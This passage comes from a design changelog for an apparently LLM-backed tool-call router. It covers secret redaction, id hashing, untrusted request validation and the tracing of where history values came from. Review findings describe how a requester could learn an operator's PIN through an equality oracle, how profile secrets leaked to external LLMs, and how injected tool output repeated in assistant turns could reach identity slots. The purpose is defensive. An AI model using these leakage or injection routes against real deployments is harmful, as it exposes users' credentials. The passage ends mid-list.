`tool`, `reply`, and the gates `T.authorized`, `T.joint[.G]`, `T.done_after` — or outside `questions` fails closed
(P0), because dropping a gate would remove a check instead of failing it (I5). A dropped slot family decodes as a
failed answer, `empty(reason=invalid)`: `⊥missing`, factor 0, flag `invalid` (`decode.dropped_result`), whatever the
slot's default or `required` — never a silent default or omission (§4.5); it routes to clarify(open). In opaque id
mode the trimmed Ballot renumbers the wire ids, so a kept call whose ids changed is re-sent too (dotted mode still
re-sends only the failed calls).

#### §3.8.2 P4/P9: a missing `authorized` fails closed (reviews #4/#8)

New: for a speculated tool of tier ≥ write (the planner always asks `T.authorized` there), `authorized = None` is a
failed answer: P4 abstains (`P4.safety.not_authorized`, reason `authorized_missing`) and the P9 `authorized` cap
applies. Read-tier tools (never asked) and unspeculated tools (P6) are unaffected.

#### §3.5.1 / §14 secrets never leave the host (reviews #3, #6; secret redaction and its review)

Amends §3.5.1 `shareable` (`None` = every profile field is shared): `state.user` never carries a secret, shareable
or not. The planner drops every top-level profile field a `secret` slot reads (`default_from: user.<field>…`) and
every field whose name is a §3.3.1 row-1 secret name (`password, token, api_key, apikey, secret, credential`,
case-insensitive) — `plan.secret_user_fields`, `build_state(..., secret_fields=...)`. Amended (fourth review): exact
names let `stripe_api_key`, `access_token`, `credentials` or `passwords` through to Jev and cassettes, so a field is
also withheld when its name holds a secret word or pair (`kinds.base.secret_named`: password(s), passwd,
passphrase, pwd, token(s), secret(s), credential(s), apikey, pin, otp, cvv, cvc; api/private/access/secret/auth key,
client secret; snake, kebab and camel case). Top-level names only: a secret nested in a shared object is sent unless
`shareable` leaves the object out. Slot-kind inference (§3.3.1 row 1) keeps the exact names. FILL's `FillRequest.frozen`
leaves out secret arguments (kind `secret` or `prov.secret`). Amended (secret redaction): the records no longer hold
the real value; see the next paragraphs. Still open (kinds area):
`kinds/text.py::_profile_inputs` reads `ctx.user_state()` without these exclusions, so an author template that
names `{user.<secret field>}` could still put the secret into an accept-Noul candidate.

Amended (secret redaction): a secret value is in no record. **Which values are secret** is a property of the catalog
alone (`jevtools.redact`), so the router and `jt.verify` find the same slots: a slot of kind `secret`; a slot whose
`default_from` is `user` (the whole profile) or `user.<field>…` with a secret field (a name `secret_named` matches, or
one a `secret` slot of the catalog reads), whatever its kind (a `derived` copy, a span slot that defaults to it); a
slot whose `default_from` names a secret sibling. A secret slot may be a record leaf or a list item; its path is
recorded (`ToolCall.secret_paths`, `[]` for a list item). A withheld profile default (`DefaultInfo.secret`) and a
derived copy (`prov.secret`) are marked at the source too.

- **The marker.** Every record holds `‹secret›` (U+2039 `secret` U+203A, `jevtools.redact.SECRET_MARKER`) at a secret
  path instead of the value, recursively inside records and lists; `None` stays `None` (an omitted argument is not a
  secret). The records: the trace's bindings (`value`; `display` is `""`) and `call`, `Decision.slots` (values and
  alternatives), `str`/`repr` of a `ToolCall` and a `Decision`, `x_jev`, the native document (`Decision.to_doc()`:
  its `call` holds the marker unless the outcome is execute, a proposal on a card being no call anyone runs;
  `to_doc(redacted=True)` redacts `tool_calls` too, and is what the LangChain and pydantic-ai adapters embed in
  message metadata, which checkpointers, LangSmith and Logfire persist), a `NOT_STATED` sentinel's default in a stored
  Ballot (`"value": "‹secret›", "secret": true`; the request sent to Jev never carried it, since a sentinel goes on the
  wire as its text and a withheld field's text is a gloss, but the stored Ballot and its hash in the trace did), the
  confirm card's text and bindings (`value_text` leaves the marker out), the options of a clarify or grid menu (a
  record shows the marker at its secret leaf; a whole secret shows the gloss of the profile default it is, `the user's
  password`, or `[secret]`), `Router.check` notes (the proposed value and the offered candidates), TOCTOU notes,
  `Guard`'s refusal text, `FeedbackLog` rows (also with `keep_arguments=True`), loop observations, the `progress`
  line of a later round's state (host history included), and pinned entities (a secret argument is never pinned).
  Cassettes store only wire bodies, which never held a secret.
- **Where the real value stays.** Only in `Decision.call` / `Decision.tool_calls` (so the native document's `call` and
  `tool_calls` and the OpenAI and Anthropic messages' tool calls, which a client must run), the calls an `Agent` ran
  (`LoopStep.call`, `LoopResult.executed`: they are `Decision.call`), the message's own tool calls in the adapters
  (LangChain `AIMessage.tool_calls`, pydantic-ai `ToolCallPart`), and the pending handle (`Pending.call` and its
  options' values, in the router's and `InMemoryPendingStore`'s memory; a menu is rendered from redacted choices and
  its `pick` actions bind the real values again; the handle's `repr` shows the marker and only the keys of `state`).
  A `PendingStore` that persists handles (Redis, a database) holds the real values and must store them as secrets:
  encrypted at rest, out of logs and backups that are not, deleted with the card's ttl.
- **Hashes are over the redacted documents; ids add a keyed HMAC of the secrets.** The trace's hashes are over the
  documents it stores. The context hash (`context_sha256`, written into the Ballot and the trace) hashes the context
  with every secret profile field (`secret_user_fields`) replaced by the marker, and the secrets in the arguments of
  the tool calls the history carries (an executed call, as the host sends it back) and of the declared observations
  replaced by it too (`kinds.base.context_sha256`, `Context.redacted_doc`). Reason: a hash over a low-entropy secret
  lets anyone holding the trace confirm a guess offline (a 4-digit PIN in 10,000 tries). Amended (second review):
  with nothing but these redacted digests in them, the ids of two decisions that differ only in a secret were equal
  (`pending_id`, `trace_id`, `decision_id`, and so the call `id` and `idempotency_key`): one router keyed the cards
  of two requesters on one pending id, so a click on A's card ran B's call with B's credential; the `Agent`'s
  deduplication answered B's call with A's result, and a call after a credential rotation with the stale one.
  **Decision:** `Router._ids` mixes in `HMAC-SHA256(id_key, real context digest ‖ real user bindings)` whenever the
  redacted documents hide a secret (`redact.secret_tag`). The key is `Router(id_key=...)`, else a random per-process
  key (`redact.ID_KEY`), never recorded or sent; without the key the HMAC confirms no guess, and decisions that differ
  in a secret never share an id. A call's `id` and `idempotency_key` stay `sha256(trace_id ‖ name ‖
  canonical(arguments))` over the **redacted** arguments, so `jt.verify` recomputes the key from what the trace holds
  (the `trace_id` it records); they differ with the secret through the `trace_id`. The same secrets give the same ids
  within a process (a retry dedupes); across processes they do so only with the same `id_key`, so a host that dedupes
  on idempotency keys across restarts, or resumes cards in another process by recomputed ids, sets one. A decision
  without a secret hashes exactly as before and its ids never depend on the key (this change moves no golden fixture;
  `secret_paths` is left out of a call's dump when empty).
- **Verify by provenance.** `jt.verify` redacts what it recomputes before comparing (re-decoded values, option
  values, clicked values): with the context a redacted binding verifies when the real value re-decodes from its
  source; without the context the profile holds the marker at every secret source (`trace._secret_profile`), so a
  binding that copies or defaults to one re-decodes to the marker. With a catalog, the new `secrets` check fails a
  trace whose secret slot holds anything but the marker (a value recorded where the marker belongs) or whose
  non-secret slot holds the marker (a value hidden behind it). Amended (second review): it also reads each stored
  Ballot (a sentinel marked `secret`, and every sentinel of a question asked of a secret slot, must carry the marker;
  `state.user` must hold no secret field) and the router's own notes about a secret slot (a `check: <slot> proposed
  …; offered …` note on a whole secret shows only the marker, a `TOCTOU: <path>: …` note on a secret path says only
  `a secret value no longer available`), since a self-consistent trace with the password in a stored Ballot passed.
  Free text elsewhere (a stored request body, the state's history) is not read for values.
- **TOCTOU** (`default_revalidate`, fixed alongside): a `derived` or `secret` slot is never checked against the
  sources (it was reported "no longer available", which re-planned a confirmed card once more: an extra card per
  confirmation); a record or union slot with parts is checked leaf by leaf; a secret slot's problem text never quotes
  the value. Amended (second review): a click binds a value without the default's provenance, so a click on the
  `NOT_STATED` default of a slot (secret or not) was re-checked against the pool, missed and re-planned; a value equal
  to the slot's current context or schema default now passes (a changed profile shows as a different value, and as
  another requester). A clicked record that holds a secret (no parts) is checked leaf by leaf: each leaf in its own
  pool or equal to its default, a secret leaf never quoted, one under a list or union not re-checked.
- **Third review (the integration of 0.3).** (1) A sibling `default_from` was resolved on its head slot only, so
  `default_from: creds.key`, where the record `creds` is not secret but its leaf `key` is, made a slot that is not
  secret: the key was on the card and in every record → a copy of a sibling's path is secret when a secret slot lies
  on that path or under it (`creds.key`, or `creds` holding one; `redact.is_secret_slot`). (2) A checked proposal binds
  no slot, and its call id hashes the redacted arguments, so two proposals `Router.check` or `Guard` got that differ
  only in a secret shared one trace id and idempotency key, and the `Agent` answered the second with the first's
  result → `Router._ids` mixes the real arguments of the call a decision carries into the HMAC when redaction hides
  something in them. (3) The Escalator and the text LLM got `_messages(ctx)` with the history's tool calls verbatim,
  so an executed call's secrets (a PIN or token bound from the profile, never typed) went to an external LLM → the
  messages carry the marker at the secret paths of the history's tool calls (`Context.redacted_doc`'s redaction).
  The user's own text and tool results are passed as they are. (4) A menu between two values of a whole-secret slot
  that are not the profile default showed `[secret]` twice, so the user could not choose → when two or more choices
  would read `[secret]`, a value the user typed is named by its place among them in the user's messages
  (`templates.SECRET_TYPED`, "[secret, the 2nd of these in your messages]"), one they did not by a number
  (`templates.SECRET_NTH`; such choices are told apart but not identified, see THREAT_MODEL §6). (5) `jt.verify`'s
  `secrets` check read only values, Ballots and the router's notes → a binding of a slot holding a secret that the
  user did not type (channel other than `user`) must show only the marker, a sentinel's name or nothing in its
  `label`, `alternatives` and `prov`; with the context, every string of the trace but digests and ids is searched
  for the profile's secret values (the leaves of every secret field), as whole tokens, skipping a value the
  conversation's own text holds (the user typed it: their words, recorded as the request). Without the context a
  value written into a note or a field of its own is not found (THREAT_MODEL §6). (6) `jevtools serve` built its
  routers without `id_key`, so its workers, and a restart, gave the same call with a secret different idempotency
  keys, and `adapters._router.derive_router` dropped a router's `id_key` from the tool-set routers it derives →
  `[serve] id_key_env` names the variable holding the key (never the TOML; set but unset or shorter than 16
  characters, the proxy refuses to start), and derived routers keep `id_key`. Tests: `tests/unit/test_secret_redaction.py`
  (the "Third review" section), `tests/serve/test_frontdoor.py::test_workers_share_secret_bearing_ids_under_the_configured_id_key`.
- **Fourth review (0.3).** (1) `fallback_payload` copied the messages unchanged, so the profile secret an executed
  call in the history carries went to `fallback_llm` → the proxy forwards the history's tool calls through
  `Redactor.of(request catalog, requester profile).arguments`, as the Escalator gets them. (2) Redaction was keyed on
  the catalog: a history call to a tool the current catalog lacks (in the proxy, any tool the request no longer
  sends) sent a withheld profile secret to Jev in a progress line, into the trace's stored request and to the
  Escalator, and moved the context hash → `redact.profile_secrets` lists the profile's secret values (the leaves a
  secret slot reads; in a field with a secret name, the leaves under a secret name, or every leaf when none has one),
  and `Redactor.of(catalog, user).arguments` replaces them in a call's arguments wherever they stand (an equal leaf,
  or a whole-token occurrence of at least `MIN_SECRET_TEXT` = 4 characters inside a string); the Jev state's progress
  lines, `context_sha256` / `context_digests`, `_messages` and the fallback use it. (3) A secret slot's runner-up was
  recorded in clear in the trace's `bindings.<slot>.alternatives` (a span, a typed password), and the third review's
  check then failed the honest card and its click → `redacted_binding` records each runner-up label of a slot
  holding a secret as the marker (a sentinel's name stays). (4) `Router.check(verify=True)` on a secret slot failed
  verify ("verified another value"): `_proposed` compared the redacted argument with the real value the `verify`
  question carried → both sides are compared redacted. (5) The confirm card's alternative of a whole-secret slot read
  `alpha-pw-1 instead` → it is named as a menu names it (`_shown_choices` over the bound value and the runner-up: the
  profile default's gloss, or `templates.SECRET_TYPED`), and left out when it could only read `[secret]` or
  `[secret 2]`; `repr` of a pending handle shows a secret slot's action label as the marker. (6) The profile scan
  failed honest traces: a short or numeric secret matched the clock, and every leaf of a secret field counted → it
  searches `profile_secrets` of at least four characters, never in an ISO timestamp or a `now` / `created_at`
  field; an all-digit secret (`redact.secret_pattern`: never inside a date or a time) is not searched for in the
  stored rounds (the host's own numbers; `_ballot_secrets` checks what the router puts there); and only the trace's
  own digests and ids are skipped, by their place (`trace._ID_FIELDS`), not every key ending in `_id`. A secret
  shorter than four characters, or a PIN in a stored request, is not found (THREAT_MODEL §6). (7) `_told_apart`
  ranked typed secrets by substring, so a value that prefixes another took its place and the option named "the 2nd"
  ran the other one → whole-token occurrences, and values whose occurrences overlap get a number (`SECRET_NTH`). (8)
  verify's report quoted the first 40 characters of a note holding a secret → it names the note's index. Tests:
  `tests/unit/test_secret_redaction.py` (the "Fourth review" section),
  `tests/serve/test_fallback.py::test_the_fallback_llm_never_gets_a_profile_secret_from_the_history`.
- **Fifth review (0.3).** (1) The fourth review's scrub replaced any value equal to a profile secret in every
  history call, catalog tools included, so a progress line hid exactly the honest value that equalled a PIN (of three
  invoices the user listed, the one shown as the marker was the PIN), in the Jev request, the stored trace and the
  fallback; it also turned dates, enum members, page numbers and ints into the marker → a call of a catalog tool is
  redacted at its secret paths only. A call to a tool the catalog lacks (no schema names its secret paths) has the
  value under any key with a secret name replaced whatever it is (no record then says which value was secret), and
  each strong profile secret (`redact.strong_secret`: at least four characters, not digits and number separators
  only, and eight or more or not letters only) replaced where a string equals it or holds it as a whole token; a
  number is never replaced. A weak secret (a PIN, a date, a word such as `email`) under another key is passed on:
  replacing a value because it equals a weak secret is the oracle (THREAT_MODEL §6). (2) Arguments that do not read
  as a JSON object (a duplicate key, double-encoded or trailing text, an array) were returned unchanged, so the
  Escalator, the text LLM and `fallback_llm` got the secret and the context hash covered it → `context.redacted_turn`
  (now public, for `serve.fallback`) replaces the whole field with the marker; a declared observation whose
  `arguments` is not an object likewise. (3) `ResolveContext.get_state` still used `Redactor(catalog)` → `Redactor.of`.
  (4) The profile scan failed an honest execute whose enum value (a tax year) equalled a PIN, and could be dodged
  through the places it skipped → a strong secret is searched everywhere but the ids and digests in their own form
  (`trace._ID_FORM`: `tr_…`, `pnd_…`, `sha256:<hex>`; `context.sources` included) and the clock at `created_at` and
  `context.now`, in strings, numbers and mapping keys; a weak one also skips the stored rounds, dates and timestamps,
  and the bound value, label and alternatives of a slot that is not secret and was bound from another channel than
  the user's. `jt.verify` with a catalog fails `decision` when `catalog_sha256` is not the catalog's. (5)
  `_told_apart` ranked a typed secret among the choices shown, so a card offering the third password typed as its
  one alternative named it "the 2nd of these", which the user reads as the second they typed → the place counts the
  shown values and the slot's pool values the user typed that are one token and strong secrets (never a word or a
  multi-word span the extractor proposed), and `templates.SECRET_TYPED` reads "[secret, the 2nd you typed]". (6)
  `Router.check` recorded a strong profile secret the proposer wrote into an argument that is not secret (an API key
  in a note) in the trace, `x_jev`, the redacted document and `explain`, and the router's trace failed its own
  verify → such a proposal is refused (`C5.check.secret`, shape `secret`) and the decision carries no call; a value
  the user typed is theirs to send and does not count. (7) `adapters.pending.pending_scope` hashed the plain profile,
  so a store key and the `x_jev` pending id gave a PIN in 10^4 tries → the profile enters with its secret fields
  (`kinds.base.secret_user_fields`) as the marker, plus `secret_tag(router.id_key, …)` of them; a profile without
  secret fields gives the same scope as before. Tests: `tests/unit/test_secret_redaction.py` (the "Fifth review"
  section).

#### §3.5.1 / §14 secrets in every outward text (open problems after 0.3.0)

Supersedes the fifth review's (1) and (6) and the strong/weak split. Hiding a secret in one place while a clear copy
stays in another tells every reader which value the marker stood for; hiding none leaks it. Neither holds if every
copy is hidden → one outward view, built at one chokepoint (`redact.Redactor`): every whole-token occurrence
(`redact.secret_pattern`) of every profile secret is `‹secret›` in every text that leaves the host or is recorded:
user and assistant turns, tool results, history call arguments, observation previews (`Redactor.outward`, read by
Jev's state, the Filler, the Escalator, the text LLM, `fallback_llm` through `fallback_payload(scrub=...)`), the
profile (`Redactor.outward_user`), candidate labels and option texts (`ballot.BallotQuestion.scrubbed`), the Ballot
document and so the request and `ballot_sha256` (values, prov and meta through the private `Ballot.hide`, carried by
`followup_ballot`, `merge_ballots` and the router's derived ballots), trace bindings, call and notes,
`Decision.slots`, the redacted native document and `repr` (`Decision.hide`), feedback rows, the context hash
(`Redactor.outward_doc`) and the ids (`ToolCall.build(shown=...)`; `Router._ids` hashes the shown values plus the
HMAC). The real values stay host side: the executable call, the pending handle, the candidates' values and the
decoding. What the requester sees (cards, menus, `x_jev`, replies, outcomes) is not part of this view: see "§3.5.1 /
§14 the requester sees no hidden value" below.
- **Which texts are secrets** (`redact.profile_secrets`). The values a secret slot reads, every value under a key
  with a secret name at any depth (`kinds.base.secret_key`: its own name, or a pair split across it and its parent:
  `card.number`, `social.security_number`), and the paths the host declares (`Context.secret_fields`, dotted; a
  request may add paths through `request_overrides`, never remove the host's). Secret words gain `ssn`, `pan`,
  `cvv2`, `cvc2`, `totp`, `mnemonic`, `passcode`, `pincode`; pairs gain social security, card number/no/num, security
  code, seed phrase, recovery/backup code(s), access/door/gate/alarm code and secret/security answer. IBAN, account and routing numbers stay out: they are shared so that others can pay, and
  hiding them would cap every payment at a card. A value is a secret by name only when the name's head says so
  (`kinds.base.secret_value_named`: the last word or pair, after an optional `code`/`value`/`number` word:
  `bank_pin`, `pin_code`, `stripe_api_key`); metadata about a secret (`otp_channel: email`,
  `password_changed: <date>`) is still withheld from Jev's state by `secret_named`, but its value is not hidden in
  every text, where it would remove honest words and dates (fifth review (1)). Deeper in the profile the same holds
  (`kinds.base.secret_nested`): `account.otp_channel` is the marker in `state.user`, as a top-level `otp_channel` is
  left out of it, and `jt.verify` fails a stored Ballot that shows one.
- **Numbers of a document's structure are not hidden** (`redact.STRUCTURAL_KEYS`, `Redactor.scrub_doc`). A
  document the router writes (a stored question, a binding, a message, an observation) keeps the numbers under
  `span`, `step`, `round`, `usage`, `latency_ms`, the probabilities and the like as they are (a value below one of
  them, a runner-up's `value`, is still hidden; `redact.VALUE_KEYS`). Hiding them corrupted the document (an
  observation's `step` failed validation and `decide` raised) and, for a span, put the marker beside the clear end of
  the span, which gave the secret back. A mention's span still gives a hidden value's length (THREAT_MODEL §6).
- **The marker may be longer than the secret.** A question text the scrub made longer than its limit is cut back
  (`ballot.BallotQuestion.scrubbed(limits=...)`: an option's or sentinel's text to `desc_max`, an accept candidate
  to `accept_max`, the instructions to `instr_max`), so preflight still passes and whether a value was hidden never
  changes what is asked; a 4,000-character note ending with a PIN raised `BallotError` before.
- **Minimum length 3** (`redact.MIN_SECRET_TEXT`). Three characters cover a CVV/CVC and short PINs; two- and
  one-character texts (`42`, `a`) occur in nearly every turn and number, so hiding them would replace honest text
  everywhere and, through the marker, still say little. A secret under three characters is not hidden (THREAT_MODEL
  §6). All-digit secrets are never matched inside a date, a time, a dotted or a digit-grouped number.
- **Public text is never hidden** (`redact.hidden_secrets`). A secret that is a whole token of the catalog's tool
  documents, of jevtools' templates and prompt constants, or of the marker itself is dropped from the hidden set:
  hiding it would rewrite the tool descriptions and question templates (and every enum member) the protocol pins,
  and the catalog is public anyway. Such a secret is not hidden anywhere, consistently.
- **A hidden value is flagged, not capped** (`Router._secret_flags`, flag `policy.HIDDEN_VALUE_FLAG`). A value
  outside the elected tool's secret paths that holds a profile secret adds the policy-input flag `hidden_value`,
  which changes no outcome; the cap `secret_value` is only for a secret beyond guessing (next entry).
- **verify.** With the context, `_profile_secret_leaks` searches every string and key of the trace, and every
  number but those of its structure (`redact.STRUCTURAL_KEYS`, which the router leaves alone; ids and digests in
  their own form and the clock at its two places are skipped too) for the hidden set of
  `Redactor.of(catalog, context)`: any clear copy fails `secrets`, stored rounds and weak secrets included, with no
  exception for a value the conversation holds (the router hides those too). A `usage.input_tokens` or `latency_ms`
  equal to a CVV no longer fails an honest trace. Without the context the checks stay structural; the marker at a
  non-secret path is allowed only with the `hidden_value` flag, which `_policy_input_problems` requires (`decision`)
  wherever a binding outside the secret paths holds the marker; `_ballot_secrets` also fails a nested secret-named
  value in `state.user` that is not the marker.
- **Pending scope** hashes the outward profile and adds `secret_tag(id_key, …)` over the whole profile when the view
  hides more than the top-level secret fields (scopes of profiles without nested secrets are unchanged).
Golden fixtures do not move: none of their profiles holds a secret that the conversation, the tools or the state
repeat. Tests: `tests/unit/test_secret_outward.py`,
`tests/property/test_secrets.py::test_a_profile_secret_anywhere_in_the_conversation_is_never_sent_or_recorded`,
`tests/property/test_secrets.py::test_a_hidden_value_executes_with_its_real_value_and_an_unguessable_one_only_after_a_click`,
`tests/property/test_secrets.py::test_a_hidden_value_reaches_a_card_and_its_click`.

#### §3.5.1 / §14 the requester sees no hidden value (review of the outward view)

Hiding every copy defeats the oracle for a reader who never saw the clear text: Jev, the LLMs the router calls, a
trace's reader. It does not for the requester, who wrote the text: a proxy client (A5) or a proposer behind `Guard`
(A2) who sees `Close ticket 7351` come back as a card naming a hidden value, `1180 or ‹secret› or 9024` in a menu, or
a refusal of the one chunk of numbers that holds the PIN, learns the operator's PIN; the review found it by bisection
in 24 calls. So nothing the requester sees may depend on whether a value it wrote equals a guessable secret →
- **Two readers, two views.** Records and the texts sent out get the outward view (previous entry). The requester's
  side (the decision's outcome and rule, cards, menus and their options, `x_jev`, `Guard`'s verdict, the handoff and
  fallback texts) shows every value as it is, but a secret beyond guessing (`redact.unguessable`: at least
  `UNGUESSABLE_MIN` = 12 characters and `UNGUESSABLE_BITS` = 64 bits of guess space from its character classes: an API
  key, a long random token; not a PIN, a CVV, a card number or a password of a few words) as the marker
  (`Redactor.requester`, `Redactor.prompt`). Only such a secret may move an outcome: an equality test on it tells
  nothing a requester could use, since nobody finds it by trying values. The records hide the card text too
  (`Decision.hide`: the redacted native document and `repr`).
- **A card's labels come from the real values** (`router._shown_as_value`): the questions' labels are scrubbed, so a
  binding, a menu choice or a card's runner-up whose label shows the marker is rendered from its real value.
- **`Router.check` refuses only a copy beyond guessing** (`C5.check.secret`, `_secret_copies`), unless the user typed
  it, catalog texts included (a secret the catalog writes is not hidden, but it still counts here and for the cap).
  This narrows the 0.3.0 rule (`strong_secret`: four characters and not digits only), which was itself an oracle for
  a short or dictionary password. A guessable copy gets the outcome of any other value; every record shows it as the
  marker.
- **The cap `secret_value`** (`policy.SECRET_VALUE_CAP`) applies only to a secret beyond guessing: a write, external
  or critical call carrying one outside a secret slot is shown on a card that shows it as the marker and says so
  (`templates.SECRET_VALUE_NOTE`); a click runs the real value. Any other hidden value only adds `hidden_value`.
- **An LLM's reply gets the value back** (`Redactor.restore`, `restore_in`). The text LLM, the Escalator, the Filler
  and `fallback_llm` read the outward view; a marker one copies into its reply or draft would show the requester
  which value it wrote is the secret, and a drafted call executed with the literal marker. When the conversation
  holds exactly one hidden secret and shows the marker for no other reason, the marker is replaced by it (the text
  LLM's reply, the Escalator's text and drafted arguments, the Filler's proposals, a relayed `fallback_llm` answer in
  `serve`, `JevChatModel.text_llm`'s reply, which now reads the outward view too). With two or more, or beside a
  secret slot's marker or a marker the conversation writes, nobody can tell which value it stands for: a draft or a
  proposal holding it is left out (never bound as the literal marker) and a reply keeps it.
- **What remains** (THREAT_MODEL §6): Jev and the LLMs answer the outward view, so a live model may answer
  `‹secret›` differently from the number it stands for, or remark on it, which a requester can read statistically;
  a reply that keeps the marker (two hidden values, or beside another marker) shows it; a decision's ids and digests
  derive from the outward view, which a requester who knew the whole context document, profile included, could
  recompute.
Golden fixtures do not move. Tests: `tests/unit/test_secret_outward.py` (the "requester sees no hidden value" and
`Router.check` sections),
`tests/property/test_secrets.py::test_what_the_requester_sees_never_tells_a_guessed_value_is_the_secret`.

#### §3.5.1 / §14 a secret slot bound from a tool result (weekly explore run, 2026-12-07)

- §3.5.1 / §14 a secret slot's label and prov outside the user's channel: the third review's `secrets` check failed
  every binding of a slot holding a secret whose channel is not `user` for any label or prov string but the marker,
  meant for a value bound from a profile field or a schema default. The weekly Hypothesis explore run drew a span
  slot that defaults to `user.password`, no password in the profile, electing `acc_90000` from a tool result: the
  router records the value as the marker and, as for any extracted value, the span as label and its mention as
  prov, which the stored Ballot's option holds in clear too (`redacted_binding` hides only the runner-ups); verify
  failed the honest trace ("its label shows a secret; its prov shows a secret"). No leak: a tool result is
  conversation text, and the outward view hides every profile secret in it before extraction → a `tool_output`
  binding is exempt from the label and prov reads when a stored Ballot's question of that slot (its `qid`, the
  call's tool, the slot's path) offers an option with the binding's label, channel and prov
  (`trace._offered_from_tool_output`); its alternatives are still read. A label or prov no option has, or a binding
  claiming `registry` or `author`, fails as before; with the context the profile scan reads everything as before.
  The router's records do not change (golden fixtures do not move). Test:
  `tests/unit/test_secret_redaction.py::test_a_secret_slot_bound_from_a_tool_result_verifies_and_a_forged_label_fails`.

#### §6.2 one preview implementation (review #14)

Replaces the 1,000-character head cut of `Observation.preview_text()`: previews live in `jevtools.preview`
(`PREVIEW_CHARS = 1_200`, `chunk_text`, `select_preview`, `text_preview`), shared by `loop.ingest_observation` and
`Context.all_observations()`. A drop-in `role: tool` message gets the same preview as an ingested result: the text
when it fits in 1,200 characters, else the chunks BM25 ranks highest against the request. An observation without a
preview (declared without one) falls back to its chunks in document order, up to 1,200 characters.

#### §5.5 budgets and token estimates (reviews #13, #18)

New: the policy's `[budget]` table is applied (`Limits.within_budget`, in `Router.__init__` and `compile_round`):
every budget setting the policy changes from its Appendix B default caps the matching limit, taking the smaller value
(`max_tokens_per_call` → `max_tokens`, `max_questions_per_call` → `max_questions`, `max_state_tokens`,
`chars_per_token`). A tighter budget takes effect; a looser one never exceeds the probed or explicit limits; a default
budget leaves them unchanged. One formula, `budget.tokens_for_chars` = `⌈chars × r / chars_per_token⌉`, serves the
planner (splits, state cuts), the pre-send check (`Limits.estimate_tokens`) and `TokenEstimator.est`. In opaque id
mode the planner counts each question's id as at least an opaque id's length (`q0001`).

#### Resume on a router serving another tool list (review #12)

Amends "a pending not held in memory, or expired, is safely re-compiled": a pending whose `state.tool` is not in the
resuming router's catalog is re-compiled too (note `pending tool '<name>' is not in the tool list: recompiled`),
also for free-text replies.

#### Router pending handles are bounded (review #9)

New: `Router.pendings` and the click-resume state are bounded together at `LIVE_MAX` (256): expired handles are
dropped on every insert and the oldest are evicted beyond the bound. An evicted handle is resumed from its `Pending`
object like any handle not held in memory (re-compiled); a string id no longer held raises `KeyError`. Handles are
not released on resume (a card may be clicked again).

#### Answer-shape guards and malformed bodies (reviews #10, #15)

Amends the §8.2 guards: Score answers are checked too (every probability in [0, 1], the expected level finite and
within `[0, levels − 1]`). The wire answer models reject non-finite numbers (NaN, ±Infinity), `DecisionResponse`
rejects a non-object `answers` (a `ValueError` → `JevProtocolError`), and `HTTPBackend` maps non-transport
`httpx.HTTPError`s (e.g. a body that fails to decode) to `JevProtocolError` without retrying. All of them end in P0.

#### §3.6 rule 5 under the family rule (review #17)

Amends the §3.6 rule 5 entry: after a late-binding or schema failure, a text slot's remaining candidates are
re-elected by the accept rule (`decode.discard_values` → `kinds.text.accept_result`): the 0.02 tie to the lower
index, content below `accept_min` → `uncovered_text`, cosmetic below `cosmetic_floor` → the next author template,
else omitted when optional, else `uncovered_text`. Other kinds keep the generic re-election.

#### §3.7 isotonic calibration pools ties (review #11)

New: `IsotonicCalibrator.fit` pools observations per distinct `C_prior` before PAV (the secondary tie approach), so
a calibration map is a function of `x`; tied priors after a violator merge no longer split into an upward-biased
block. Zero-weight points are ignored.

### Kinds, extractors, sources (kinds, extract, sources, spec)

Regression tests are in `tests/unit/`: `test_source_specs.py`, `test_kinds_base.py`, `test_kinds_scalars.py`,
`test_kinds_temporal.py`, `test_kinds_composite.py`, `test_kinds_ref.py`, `test_kinds_enum.py`,
`test_extract_numbers.py` and `test_extract_temporal.py`.

#### Proxy: per-request source specs are data only (#1)

Replaces "a full spec is built as given" in the Proxy section.

A per-request full spec (`extra_body.jevtools.sources.<name> = {...}`) is untrusted input. `sources.specs.request_spec`
validates it:
- It may carry only data fields: `rows`/`paths`, `key`, `label`, `describe`, `match`, `provides`, `attrs`,
  `synonyms`, `list_fields`, `list_sep`, `item`, `retriever`, `send_whole_if_under`, `k`, `recency`, `hierarchy`,
  `groups`.
- Its `type`/`kind` must be `registry` or `files`, and it needs inline `rows`.
- `function`, `options`, `path`, `rows_file`, `paths_file` and `channel` raise `ValueError`, which becomes a 400
  `jevtools_bad_sources`. This happens before anything is imported, called or read.

`module:function` providers and file-backed sources stay in the operator's `jevtools.toml` only (SPEC §7.2.4).

#### §3.4.2 / §4.2.1: history candidates inherit a traced origin (#2)

This refines "a `history` candidate is admitted only if its `origin` channel is also admitted (or trusted)". A
missing origin no longer counts as trusted.

`kinds.common.trace_history` runs in `finalize_pool` before dedupe. It gives each assistant-turn mention candidate
(`history`, no origin) an origin:
- If an observation contains the value, or a `tool_output` entity has it, the origin is `tool_output`.
- Otherwise, if the user's own turns contain it, the origin is `user`.
- Otherwise, if a registry row is keyed by it, the origin is `registry`. A trusted entity gives its own origin.
- Otherwise the origin is `tool_output`, because untraceable assistant text is untrusted.

A history copy of a value that is also in the pool from an untrusted channel, or held by an untrusted entity, takes
that least-trusted origin. Dedupe compares effective channels, so a history copy counts at its origin's trust. An
assistant turn that repeats an injected tool output therefore no longer reaches an external identity slot (§6.6,
E10 "planted in history").

Not changed here, because it is outside this area: the entity store's "merge keeps the most trusted origin seen" and
the origin `history` of assistant regex entities (loop.py), `BallotOption.from_candidate` copying `channel` rather than
`effective_channel` (ballot.py), and `admits()` treating `origin is None` as trusted (candidates.py).

#### §3.6 rule 2: pooled Choice mass is clamped (#4, #16)

Labels that decode to one value pool their mass. A pooled mass above 1 is rounding, and it is clamped to 1. It is
never renormalized, so I3 holds. `elect` also clamps the factor at 1. A Choice whose sent labels sum to more than
`1 + SUM_TOLERANCE` (0.05) is not a distribution and fails closed (`no_answer`, factor 0).

#### §4.2.5 factorized temporal slots with a default (#5)

When both parts are `NOT_STATED`, the joint mass (`D_date(NS) · D_time(NS)`) goes to the slot default. A date with no
time, or a time with no date, is incomplete: that mass goes to ⊥missing. A part is never combined with a piece of the
default. Decoding combines only offered part values with positive mass.

#### §4.2.9 arrays of objects keep their leaves' flags and channel (#6)

A list of records now passes on its leaf flags (`presence_conflict`, `order_sensitive`, `no_answer`) and its
least-trusted non-bottom leaf channel, the same way `record.assemble` does. The leaf qids are added to `qids`.

#### §4.2.1 claiming: weak temporal readings (#7, #8)

A temporal mention with no temporal evidence is *weak*: it is emitted, but it never claims the numbers it covers.
The mention carries `attrs["claims"] = False`, which `Mention.claims` reads and `claim()` skips. Weak mentions are:
